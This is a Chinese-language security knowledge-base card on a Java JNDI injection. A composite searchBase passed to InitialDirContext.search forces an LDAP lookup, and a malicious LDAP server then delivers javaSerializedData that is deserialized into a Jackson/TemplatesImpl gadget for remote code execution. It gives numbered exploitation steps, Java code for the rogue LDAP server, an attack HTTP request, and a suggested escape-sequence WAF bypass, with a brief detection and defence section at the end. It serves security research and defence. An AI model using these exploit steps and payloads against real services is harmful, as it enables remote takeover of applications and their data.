---
id: web-java-deser-jndi-search-entry-composite-name-javaserializeddata
title: search 入口的 JNDI 注入：searchBase 用分隔符拆成复合名逼出 c_lookup，恶意 LDAP 借 javaSerializedData 反序列化
type: scenario
domain: web
path: web/java/deserialization/jndi
technique: jndi-search-composite-name-forced-lookup-javaserializeddata
tags:
- java
- jndi
- ldap
- deserialization
- search
- javaserializeddata
- jackson
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1165
  verified_at: '2026-12-13T14:43:37+08:00'
  notes: 已对照原文及 7 张图片核对：p_parseComponent 按 CompositeName 拆分、单段名走 c_search、a/ 前缀复合名经 c_resolveIntermediate_nns 桥接 c_lookup、c_lookup 中 setReturningObjFlag(true) 后 Obj.decodeObject 检查 javaClassName 非空再取 javaSerializedData 走 readObject 的链条与原文代码及调试截图一致；图 07 显示 searchBase 以 a/ 前缀成功触发并弹出计算器，端到端 RCE 成立；WAF 绕过原文未实测，已改为推演表述；PoC 未本机复跑；原文测试 JDK 8u65 属环境版本未写入 affected_versions
url: /docs/web/java/deserialization/jndi/web-java-deser-jndi-search-entry-composite-name-javaserializeddata/
draft: false
kb_aliases:
- search 入口 JNDI 注入
- InitialDirContext.search 注入
- searchBase 复合名触发 lookup
- JNDI search 打 LDAP 反序列化
- c_resolveIntermediate_nns 到 c_lookup
---

## 一句话结论

当应用把 LDAP 环境参数与 `searchBase`/`filter` 交给用户、调用 `new InitialDirContext(props).search(searchBase, filter, null)` 时，即使代码里没有 `lookup()`，也能打 JNDI 注入：把 `searchBase` 写成含分隔符 `/` 的复合名（如 `a/dc=xxx,dc=yyy`），`p_resolveIntermediate` 会把首段当中间上下文解析而走进 `c_lookup`，恶意 LDAP 服务在响应条目里放 `javaSerializedData` 属性，客户端 `Obj.decodeObject → deserializeObject → readObject` 直接反序列化本地 gadget，完成 RCE。

## 原理

- **search 的调用链**：`InitialDirContext.search` → `PartialCompositeDirContext.search` → `p_search` → `p_resolveIntermediate`。`p_parseComponent` 把 `searchBase` 按 `CompositeName` 语法用分隔符 `/` 拆成 head/tail 两个 `Name`。
- **单段名走 c_search**：若 `searchBase` 没有分隔符（如 `dc=aaa,dc=bbb`），解析出的 tail 为空，`p_resolveIntermediate` 状态置 2，`p_search` 直接调 `c_search`，不触发 lookup，也就没有对象解码。
- **复合名走 c_lookup**：若写成 `a/dc=aaa,dc=bbb`，tail 非空且首元素非空字符串，`p_resolveIntermediate` 调 `c_resolveIntermediate_nns(head, ...)`，其实现第一步就是 `this.c_lookup(var1, var2)`——search 由此被桥接为对首段 `a` 的一次 LDAP lookup。
- **lookup 必然解码对象**：`LdapCtx.c_lookup` 内 `new SearchControls()` 后设 `setReturningObjFlag(true)`，执行 `doSearchOnce(..., true)`；服务器返回条目的 Attributes 交给 `Obj.decodeObject`。外层条件要求属性 `javaClassName`（`Obj.JAVA_ATTRIBUTES[2]`）非 null 才会进入解码。
- **decodeObject 的序列化数据分支**：`Obj.decodeObject` 先取 `javaCodeBase`（`JAVA_ATTRIBUTES[4]`，本例为空）构造 classloader；随后若 `attrs.get(JAVA_ATTRIBUTES[1])`（`javaSerializedData`）非 null，直接 `deserializeObject((byte[]) value, classLoader)`，内部 `new ObjectInputStream(new ByteArrayInputStream(bytes)).readObject()`；只有该属性缺失时才走 `javaRemoteLocation`（RMI）或 javaNamingReference 分支。
- **为什么成立**：JNDI LDAP provider 把「逐级解析复合名的中间上下文」实现为 lookup，而 lookup 的返回对象解码路径与显式 `lookup()` 完全相同。开发者只以为 search 是只读查询，实际 `searchBase` 的结构会决定是否走进带反序列化的 lookup 路径。
- **gadget 选择**：目标仅有 jackson 依赖时可用 Jackson 原生链——`BadAttributeValueExpException.val = POJONode(TemplatesImpl)`，生成端先用 javassist 删除 `BaseJsonNode.writeReplace`，反序列化时 BAVE.readObject → `val.toString()` → POJONode 经 Jackson 序列化触发 TemplatesImpl getter → `newTransformer()` defineClass 执行 `_bytecodes`。该链单独成卡（见关联），本卡只把它当 payload。

## 触发条件

- 应用存在 `InitialDirContext.search(searchBase, filter, ...)` 且环境属性（`java.naming.provider.url`、`java.naming.factory.initial=com.sun.jndi.ldap.LdapCtxFactory`）由用户输入拼接；这常见于把「LDAP 查询 IP/端口/查询串」做成接口参数的场景。
- 攻击者可控制 LDAP 服务器地址（原文对 ip 仅校验 `^[0-9.]+$`，直接用 IP 字面量即可通过）并监听其端口，目标进程可出网。
- `searchBase` 至少两级复合名（含 `/`），首段非空，才能从 `p_search` 分支到 `c_resolveIntermediate_nns → c_lookup`。
- 目标 JDK 的 LDAP provider 允许 `javaSerializedData` 反序列化（`com.sun.jndi.ldap.object.trustSerialData` 默认放行的版本窗口；与 `trustURLCodebase` 是两套独立开关）。
- 目标 classpath 存在可用反序列化 gadget。

## 利用步骤

1. 起恶意 LDAP 服务（如 UnboundID `InMemoryDirectoryServer` + `InMemoryOperationInterceptor`）：在 `processSearchResult` 里取 `result.getRequest().getBaseDN()` 作为条目 DN，添加 `javaClassName` 与 `javaSerializedData`（gadget 序列化字节 Base64 解码后放入），然后 `sendSearchEntry` 并返回 `LDAPResult(0, ResultCode.SUCCESS)`。
2. 生成 gadget 字节：Jackson 原生链（javassist 删 `BaseJsonNode.writeReplace` → `TemplatesImpl._bytecodes` 填恶意 AbstractTranslet 字节码、`_name`/`_tfactory=null` → `POJONode` 包裹后反射塞进 `BadAttributeValueExpException.val`），整体序列化再 Base64。
3. 向接口提交 JSON：`{"ip":"攻击者IP","port":1389,"searchBase":"a/dc=xxx,dc=yyy","filter":"ObjectClass=xxx"}`；`searchBase` 的首段随意，关键是带 `/`。
4. 服务端 `search` 解析复合名 → `c_lookup("a")` 向恶意 LDAP 发查询 → 收到带 `javaSerializedData` 的条目 → `decodeObject` → `readObject` 执行 gadget。
5. 无回显场景用 DNS/HTTP 外带或写文件验证；原文最终在 Burp 响应中直接弹出计算器证明链路成立。

## PoC

LDAP 服务端关键片段（返回序列化数据，无需 javaCodeBase）：

```java
protected void sendResult(InMemoryInterceptedSearchResult result, String base, Entry e)
        throws LDAPException, IOException {
    e.addAttribute("javaClassName", "foo");
    e.addAttribute("javaSerializedData", Base64.decode(payloadBase64));
    result.sendSearchEntry(e);
    result.setResult(new LDAPResult(0, ResultCode.SUCCESS));
}
```

触发请求（`searchBase` 带 `/` 即进入 lookup；`=`、`/` 可用 JSON 的 `\\u003D`、`\\u002F` 转义尝试绕过字符白名单 WAF，原文未实测）：

```http
POST /index HTTP/1.1
Content-Type: application/json

{"ip":"127.0.0.1","port":1389,"searchBase":"a/dc=aaa,dc=bbb","filter":"ObjectClass=aaa"}
```

## 变体与关联

- 同一 `Obj.decodeObject/javaSerializedData` 反序列化通道的经典 lookup 入口版本见 [[web-java-deserialization-jndi-ldap-javaserializeddata-deser]]；本卡补充的是「search 入口经复合名桥接 c_lookup」这一入口侧手法。
- `LdapAttribute.getAttributeDefinition` 反序列化 sink 同样用 `CompositeName("a//b")` 保证进入中间节点解析并触发 `c_lookup`，见 [[web-java-deser-jndi-ldapattribute-getattributedefinition-sink]]；两卡共用「复合名逼出中间上下文解析」的原理，但入口分别在应用 API 与反序列化 sink。
- 文中使用的 Jackson 原生 gadget 链（BAVE→POJONode→TemplatesImpl，含 writeReplace 处理）见 [[web-java-deser-jackson-pojonode-bava-writereplace-templatesimpl]]。
- 高版本 JDK 收紧 `trustSerialData` 后该通道失效，可改走 `javaNamingReference` 本地工厂/BEANFactory 等本地类路径绕过，见 [[web-java-deserialization-jndi-high-version-beanfactory-el]]。
- WAF 变体：入口对原始请求体做字符白名单（如只允许 `[{}0-9a-zA-Z"\\:,.]*`，禁 `=`、`/`）时，可尝试用 JSON 字符串的 `\\u003D`、`\\u002F` 转义——原始字节只含反斜杠和字母数字能过正则，Jackson 反序列化后还原成 `=`、`/` 再进入 `searchBase`；原文为聚焦 search 研究直接移除了 WAF，此绕过属推演未经实测（其最终请求中 `=` 已写成 `\\u003D`，但 `/` 仍为直写且无 WAF 拦截）。

## 检测与防御

- 代码层：绝不把用户可控值拼进 JNDI 环境属性或 `java.naming.factory.initial`；`search()`/`searchBase` 与 `lookup()` 同样按注入入口对待，`searchBase` 应白名单固定 DN 或禁止含分隔符。
- 运行时：升级 JDK 并显式设置 `com.sun.jndi.ldap.object.trustSerialData=false`（配合 `trustURLCodebase=false`），对反序列化入口启用 JEP 290 `ObjectInputFilter`。
- 监控：JDK 进程对外发起 LDAP 连接、请求 `searchBase` 含 `/` 的复合名、LDAP 响应含 `javaSerializedData`/`javaRemoteLocation` 属性、以及随后对象反序列化中的高危类（TemplatesImpl、BAVE、POJONode 等）。
